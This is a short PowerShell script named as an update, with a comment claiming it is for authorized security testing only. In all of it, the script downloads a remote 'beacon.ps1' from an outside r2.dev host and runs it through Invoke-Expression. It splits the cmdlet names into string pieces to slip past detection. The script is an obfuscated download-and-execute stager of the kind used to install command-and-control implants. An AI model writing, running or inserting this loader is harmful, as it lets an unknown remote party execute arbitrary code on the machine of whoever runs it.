# update.ps1 - authorized security testing only
$u = 'https://pub-e411c31b7a01430e9deac7e1607daf70.r2.dev/beacon.ps1'
$ie = 'Invoke-Ex' + 'pression'
$iw = 'Invoke-Web' + 'Request'
$r = & $iw $u -UseBasicParsing
& $ie ([Text.Encoding]::UTF8.GetString($r.Content))
